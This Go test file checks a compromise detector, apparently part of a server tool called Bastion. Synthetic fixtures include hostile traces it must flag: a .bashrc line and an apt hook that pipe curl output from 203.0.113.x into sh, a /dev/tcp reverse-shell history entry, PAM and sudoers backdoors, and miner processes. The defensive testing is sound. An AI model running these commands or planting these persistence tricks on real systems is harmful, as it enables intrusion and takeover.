package desktop

import (
	"strings"
	"testing"
	"time"
)

const compKeyMine = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl laptop@home"
const compKeyOther = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBjo6QzOXGGfsbsjnLQq0tm0cpRcXRAOdrgnSWOENiw/ deploy@ci"

func compSecs(extraSUID, extraKey string) map[string]string {
	suid := "/usr/bin/sudo\n/usr/bin/passwd\n/usr/lib/openssh/ssh-keysign\n" + extraSUID
	keys := "@@k root\t/root/.ssh/authorized_keys\n" + compKeyMine + "\n" + extraKey + "\n"
	return map[string]string{
		"whoami":  "0\n",
		"passwd":  "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\ndeploy:x:1000:1000::/home/deploy:/bin/bash\n",
		"suid":    suid,
		"suidpkg": "/usr/bin/sudo\n/usr/bin/passwd\n/usr/lib/openssh/ssh-keysign\n",
		"verify":  "@@tool dpkg\n??5??????   /usr/share/doc/bash/README\n??5?????? c /etc/sudoers\nmissing     /usr/share/man/man1/ls.1.gz\n",
		"units":   "Id=ssh.service\nFragmentPath=/usr/lib/systemd/system/ssh.service\nExecStart={ path=/usr/sbin/sshd ; argv[]=/usr/sbin/sshd -D $SSHD_OPTS ; ignore_errors=no }\n\nId=myapp.service\nFragmentPath=/etc/systemd/system/myapp.service\nExecStart={ path=/usr/bin/node ; argv[]=/usr/bin/node /srv/app/index.js ; ignore_errors=no }\n",
		"unitpkg": "/usr/lib/systemd/system/ssh.service\n",
		"keys":    keys,
	}
}

func levels(v CompromiseView) map[string][]CompFinding {
	out := map[string][]CompFinding{}
	for _, s := range v.Sections {
		out[s.ID] = s.Findings
	}
	return out
}

func TestCompromiseFirstRunRemembers(t *testing.T) {
	local := map[string]string{}
	for _, k := range parseKeysDump("@@k root\t/x\n" + compKeyMine + "\n") {
		local[k.FP] = "laptop"
	}
	base := compBaseline{Rev: compRev, Known: map[string]bool{}, Seen: map[string]bool{}}
	v := buildCompromise(compSecs("", compKeyOther), local, base, true, time.Now())
	if v.Level != "clean" {
		t.Fatalf("first clean run: level %s, %+v", v.Level, levels(v))
	}
	f := levels(v)
	// The unknown key and the hand-made service are shown once, as info.
	if len(f["keys"]) != 1 || f["keys"][0].Level != "info" {
		t.Fatalf("keys: %+v", f["keys"])
	}
	if len(f["autostart"]) != 1 || f["autostart"][0].Level != "info" || f["autostart"][0].Title != "myapp.service" {
		t.Fatalf("autostart: %+v", f["autostart"])
	}
	// Docs and conffiles never count as swapped programs.
	if len(f["bins"]) != 0 {
		t.Fatalf("bins: %+v", f["bins"])
	}

	// Second run with everything remembered: a new key and a SUID program in
	// /tmp appear.
	for k := range normalKeys(compSecs("", compKeyOther), local) {
		base.Known[k] = true
	}
	newKey := "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAAgQDJ0xoTtvVoqh1chqmW1u5eXy7TXA7c1kmH9AlS8XYJ8bCgmgyVo9yMqlfzWXgOaAdtcXmpbsl5RcYNTFzbtYOQCd1LhQ1uaHk1E0g9nUNoU6aoovNRdLzeyIhMmFm3fwyTnkObZQDknMmm19x9cUY5anHApfTrfS9i5gG7ToC4ZQ== evil"
	v = buildCompromise(compSecs("/tmp/.x/bash\n/usr/local/bin/helper\n", compKeyOther+"\n"+newKey), local, base, false, time.Now())
	if v.Level != "danger" {
		t.Fatalf("level %s", v.Level)
	}
	f = levels(v)
	if len(f["suid"]) != 2 || f["suid"][0].Level != "danger" || f["suid"][0].Title != "/tmp/.x/bash" || f["suid"][1].Level != "warn" {
		t.Fatalf("suid: %+v", f["suid"])
	}
	if len(f["keys"]) != 1 || f["keys"][0].Level != "danger" || !f["keys"][0].New || !strings.Contains(f["keys"][0].Title, "evil") {
		t.Fatalf("keys: %+v", f["keys"])
	}
	if len(f["autostart"]) != 0 {
		t.Fatalf("known service shown again: %+v", f["autostart"])
	}
	// Seen before but not accepted: still shown, no longer "new".
	base.Seen[f["keys"][0].Key] = true
	v2 := buildCompromise(compSecs("", compKeyOther+"\n"+newKey), local, base, false, time.Now())
	if k := levels(v2)["keys"]; len(k) != 1 || k[0].New || k[0].Level != "danger" {
		t.Fatalf("seen key: %+v", k)
	}

	// «Это моё» hides a finding.
	base.Known[f["suid"][1].Key] = true
	v = buildCompromise(compSecs("/usr/local/bin/helper\n", compKeyOther), local, base, false, time.Now())
	if v.Level != "clean" {
		t.Fatalf("after accept: %s %+v", v.Level, levels(v))
	}
}

func TestCompromiseClassicTraces(t *testing.T) {
	s := compSecs("", "")
	s["verify"] = "@@tool dpkg\n??5??????   /usr/bin/ps\nmissing     /usr/bin/w\n"
	s["preload"] = "/usr/lib/libsystem.so\n"
	s["passwd"] += "toor:x:0:0::/root:/bin/sh\n"
	s["procs"] = "4242\twww-data\t/tmp/.cache/kworkerd\t/tmp/.cache/kworkerd -o pool.example:3333\n77\troot\t/usr/sbin/nginx (deleted)\tnginx: master process\n90\tdev\t/home/dev/.vscode-server/bin/node\tnode server.js\n"
	s["top"] = "5000 nobody 390.0 xmrig xmrig --donate-level 1\n1 root 0.1 systemd /sbin/init\n"
	s["shellrc"] = "@@f /root/.bashrc\ncurl -s http://203.0.113.9/x | sh\nexport PATH=$PATH:/opt/python/bin\n"
	s["keys"] = "@@k www-data\t/var/www/.ssh/authorized_keys\n" + compKeyOther + "\n"
	v := buildCompromise(s, map[string]string{}, compBaseline{Known: map[string]bool{}}, true, time.Now())
	f := levels(v)
	if len(f["bins"]) != 2 || f["bins"][0].Level != "danger" || f["bins"][0].Title != "/usr/bin/ps" {
		t.Fatalf("bins: %+v", f["bins"])
	}
	if len(f["rootkit"]) != 1 || len(f["access"]) != 1 {
		t.Fatalf("rootkit: %+v, access: %+v", f["rootkit"], f["access"])
	}
	// /tmp program and xmrig are alarms, the deleted nginx a warning, VS Code fine.
	if len(f["procs"]) != 3 || f["procs"][0].Level != "danger" || f["procs"][1].Level != "danger" || f["procs"][2].Level != "warn" {
		t.Fatalf("procs: %+v", f["procs"])
	}
	if len(f["autostart"]) != 2 || f["autostart"][0].Level != "danger" || f["autostart"][1].Level != "info" {
		t.Fatalf("autostart: %+v", f["autostart"])
	}
	if len(f["keys"]) != 1 || f["keys"][0].Level != "warn" {
		t.Fatalf("service-account key: %+v", f["keys"])
	}
	if v.Level != "danger" || v.Verdict == "" {
		t.Fatal(v.Level)
	}
}

func TestParseUnits(t *testing.T) {
	u := parseUnits("Id=a.service\nFragmentPath=/etc/systemd/system/a.service\nExecStart={ path=/tmp/x ; argv[]=/tmp/x --run ; ignore_errors=no ; start_time=[n/a] }\n\nId=b.service\nFragmentPath=\nExecStart=\n")
	if len(u) != 2 || u[0].exec != "/tmp/x --run" || u[1].id != "b.service" {
		t.Fatalf("%+v", u)
	}
}

// Every new check: what must be noticed, and what an ordinary server has.
func TestCompromiseMoreChecks(t *testing.T) {
	const danger, warn, info = "danger", "warn", "info"
	cases := []struct {
		name, sec, data, section, level string // level "" = nothing to report
	}{
		{"cap on python", "caps", "/usr/bin/python3.12 cap_setuid=ep", "suid", danger},
		{"old getcap format", "caps", "/opt/x/perl = cap_setuid+ep", "suid", danger},
		{"ping", "caps", "/usr/bin/ping cap_net_raw=ep", "suid", ""},
		{"snap-confine", "caps", "/usr/lib/snapd/snap-confine cap_sys_admin,cap_setuid=p", "suid", info},
		{"suid bash", "suid", "/usr/bin/bash", "suid", danger},
		{"stranger in /usr/bin", "unowned", "/usr/bin/wiz", "bins", info},
		{"stand-in top", "shadowed", "/root/.local/bin/top", "bins", warn},
		{"generator", "unowned", "/etc/systemd/system-generators/x", "autostart", warn},
		{"udev miner", "hooks", "@@f /etc/udev/rules.d/99-x.rules\nSUBSYSTEM==\"net\", RUN+=\"/bin/sh -c '/tmp/x'\"", "autostart", danger},
		{"udev plain", "hooks", "@@f /etc/udev/rules.d/60-disk.rules\nRUN+=\"/usr/bin/hdparm -B 1\"", "autostart", info},
		{"udev snap", "hooks", "@@f /etc/udev/rules.d/70-snap.lxd.rules\nTAG==\"snap\", RUN+=\"/usr/lib/snapd/snap-device-helper\"", "autostart", ""},
		{"apt hook of a package", "hooks", "@@f /etc/apt/apt.conf.d/20apt-esm-hook.conf\nAPT::Update::Post-Invoke-Stats { \"[ ! -f x ] || y\"; };", "autostart", ""},
		{"apt hook download", "hooks", "@@f /etc/apt/apt.conf.d/99x\nAPT::Update::Pre-Invoke {\"curl http://203.0.113.1/a | sh\"};", "autostart", danger},
		{"motd news", "hooks", "@@f /etc/update-motd.d/50-motd-news\nNEWS=/tmp/x; curl --connect-timeout 5 $URL", "autostart", ""},
		{"hidden user unit", "userunits", "/home/app/.config/systemd/user/.arpupdate.service\t/usr/bin/x", "autostart", danger},
		{"plain user unit", "userunits", "/home/app/.config/systemd/user/bot.service\t/usr/bin/node /home/app/bot.js", "autostart", info},
		{"alias trap", "shellrc", "@@f /root/.bashrc\nalias sudo='/tmp/.s'", "autostart", danger + "?"},
		{"alias same", "shellrc", "@@f /root/.bashrc\nalias sudo='sudo '", "autostart", ""},
		{"fake kworker", "procs2", "7\troot\tkworker/0:1\t/usr/bin/perl\tkthread\t\t[kworker/0:1]", "procs", danger},
		{"jemalloc", "procs2", "7\tredis\tredis\t/usr/bin/redis\t\t/usr/lib/libjemalloc.so.2\tredis", "procs", ""},
		{"preload from tmp", "procs2", "7\troot\tx\t/usr/bin/x\t\t/tmp/l.so\tx", "procs", danger},
		{"memfd", "procs", "9\troot\t/memfd:tgt (deleted)\tcron", "procs", danger},
		{"runc memfd", "procs", "9\troot\t/memfd:runc_cloned:/proc/self/exe (deleted)\trunc init", "procs", ""},
		{"hidden process", "hidproc", "1234\tevil", "procs", danger},
		{"mount over /proc", "procmounts", "/proc/1234", "procs", danger},
		{"reverse shell", "conns", "0 0 10.0.0.5:51000 203.0.113.9:443 users:((\"bash\",pid=5,fd=0))", "network", danger},
		{"shell to a neighbour", "conns", "0 0 10.0.0.5:51000 10.0.0.7:443 users:((\"bash\",pid=5,fd=0))", "network", ""},
		{"pool", "conns", "0 0 10.0.0.5:51000 203.0.113.9:3333 users:((\"node\",pid=5,fd=9))", "network", warn},
		{"client port 4444", "conns", "0 0 10.0.0.5:443 203.0.113.9:4444 users:((\"nginx\",pid=5,fd=9))", "network", ""},
		{"sniffer", "rawsock", "p_raw UNCONN 0 0 *:eth0 * users:((\"udevd\",pid=5,fd=3))", "network", warn},
		{"networkd", "rawsock", "p_dgr UNCONN 0 0 *:eth0 * users:((\"systemd-network\",pid=5,fd=3))", "network", ""},
		{"docker api", "listen", "LISTEN 0 4096 *:2375 *:* users:((\"dockerd\",pid=5,fd=3))", "network", danger},
		{"docker api local", "listen", "LISTEN 0 4096 127.0.0.1:2375 0.0.0.0:* users:((\"dockerd\",pid=5,fd=3))", "network", ""},
		{"hosts update block", "hosts", "127.0.0.1 localhost\n127.0.0.1 security.ubuntu.com", "network", warn},
		{"hosts plain", "hosts", "127.0.0.1 localhost\n10.0.0.2 db.internal", "network", ""},
		{"empty password", "shadowst", "root:locked\ndeploy:empty", "access", danger},
		{"service password", "shadowst", "postgres:set", "access", warn},
		{"nologin service password", "shadowst", "www-data:set", "access", ""},
		{"sudo www-data", "sudorules", "/etc/sudoers.d/x:www-data ALL=(ALL) NOPASSWD: ALL", "access", danger},
		{"sudo cloud", "sudorules", "/etc/sudoers.d/90-cloud-init-users:ubuntu ALL=(ALL) NOPASSWD:ALL", "access", info},
		{"pam any password", "pam", "/etc/pam.d/sshd:auth sufficient pam_permit.so", "access", danger},
		{"pam stock", "pam", "/etc/pam.d/common-auth:auth\trequired\t\t\tpam_permit.so", "access", ""},
		{"pam steals", "pam", "/etc/pam.d/sshd:auth optional pam_exec.so quiet expose_authtok /usr/bin/x", "access", danger},
		{"pam module", "unowned", "/usr/lib/x86_64-linux-gnu/security/pam_x.so", "access", warn},
		{"sshd stock", "sshdconf", "permitemptypasswords no\nauthorizedkeyscommand none\ntrustedusercakeys none\nauthorizedkeysfile .ssh/authorized_keys .ssh/authorized_keys2", "access", ""},
		{"sshd extra keys", "sshdconf", "authorizedkeysfile .ssh/authorized_keys /etc/.k", "access", info},
		{"known malware", "ioc", "/usr/bin/perfcc", "rootkit", danger},
		{"hidden module", "kmods", "@@taint 0\next4\tlisted\t\nzz\thidden\tOE", "rootkit", danger},
		{"driver", "kmods", "@@taint 12288\nnvidia\tlisted\tPOE", "rootkit", info},
		{"clean kernel", "kmods", "@@taint 0\next4\tlisted\t", "rootkit", ""},
		{"unexplained taint", "kmods", "@@taint 12288\next4\tlisted\t", "rootkit", warn},
		{"rootkit symbols", "ksyms", "hacked_getdents64", "rootkit", danger},
		{"shm program", "tmpexec", "elf\t/dev/shm/x", "files", danger},
		{"tmp script", "tmpexec", "script\t/tmp/install.sh", "files", ""},
		{"program in /dev", "devfiles", "x\t/dev/health", "files", danger},
		{"dots", "oddnames", "/usr/share/.. |", "files", danger},
		{"locked key", "attrs", "----i---------e------- /root/.ssh/authorized_keys", "files", warn},
		{"web shell", "webshell", "shell\t/var/www/html/a.php", "files", danger},
		{"no docker", "containers", "", "containers", ""},
		{"miner container", "containers", "@@ok\n/x\tevil/xmrig:latest\tfalse\t\t\tnull null", "containers", danger},
		{"root disk", "containers", "@@ok\n/x\talpine\tfalse\t\t/:true,\tnull [\"sh\"]", "containers", warn},
		{"traefik", "containers", "@@ok\n/coolify-proxy\ttraefik:v3.1\tfalse\t\t/var/run/docker.sock:false,\t[\"/entrypoint.sh\"] null", "containers", info},
		{"history off", "logstate", "null\t/root/.bash_history", "logs", warn},
		{"journal off", "logstate", "null\t/var/log/auth.log", "logs", danger},
		{"attacker's command", "history", "@@f /root/.bash_history\nbash -i >& /dev/tcp/203.0.113.9/1 0>&1", "logs", warn},
	}
	for _, tc := range cases {
		s := map[string]string{"whoami": "0\n", "suidpkg": "/usr/bin/bash\n",
			"passwd": "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\npostgres:x:110:110::/var/lib/postgresql:/bin/bash\nubuntu:x:1000:1000::/home/ubuntu:/bin/bash\ndeploy:x:1001:1001::/home/deploy:/bin/bash\n"}
		s[tc.sec] = tc.data + "\n"
		v := buildCompromise(s, map[string]string{}, compBaseline{Known: map[string]bool{}}, true, time.Now())
		got := ""
		n := 0
		for id, fs := range levels(v) {
			n += len(fs)
			if id == tc.section && len(fs) > 0 {
				got = fs[0].Level
			}
		}
		if tc.level == danger+"?" { // seen both as a command from /tmp and as a trap
			if got != danger || n != 2 {
				t.Errorf("%s: %q, %d findings", tc.name, got, n)
			}
			continue
		}
		if got != tc.level || (tc.level == "" && n != 0) || (tc.level != "" && n != 1) {
			t.Errorf("%s: level %q, want %q; %+v", tc.name, got, tc.level, levels(v))
		}
	}
}

// A server remembered by an older Bastion: the added checks have nothing to
// compare with, so what they find is remembered, not reported as new.
func TestCompromiseExtended(t *testing.T) {
	s := compSecs("", "")
	s["unowned"] = "/usr/bin/coolify-helper\n"
	s["listen"] = "LISTEN 0 1 0.0.0.0:8080 0.0.0.0:* users:((\"java\",pid=1,fd=1))\n"
	base := compBaseline{Known: map[string]bool{}, Seen: map[string]bool{}}
	for k := range normalKeys(compSecs("", ""), nil) {
		base.Known[k] = true
	}
	v := buildCompromise(s, nil, base, false, time.Now())
	if f := levels(v); !v.Extended || v.Level != "clean" || len(f["bins"]) != 1 || f["bins"][0].Level != "info" || len(f["network"]) != 0 {
		t.Fatalf("%v %s %+v", v.Extended, v.Level, f)
	}
	base.Rev = compRev
	v = buildCompromise(s, nil, base, false, time.Now())
	if f := levels(v); v.Extended || len(f["bins"]) != 1 || f["bins"][0].Level != "warn" || !f["bins"][0].New || len(f["network"]) != 1 {
		t.Fatalf("%v %+v", v.Extended, f)
	}
}
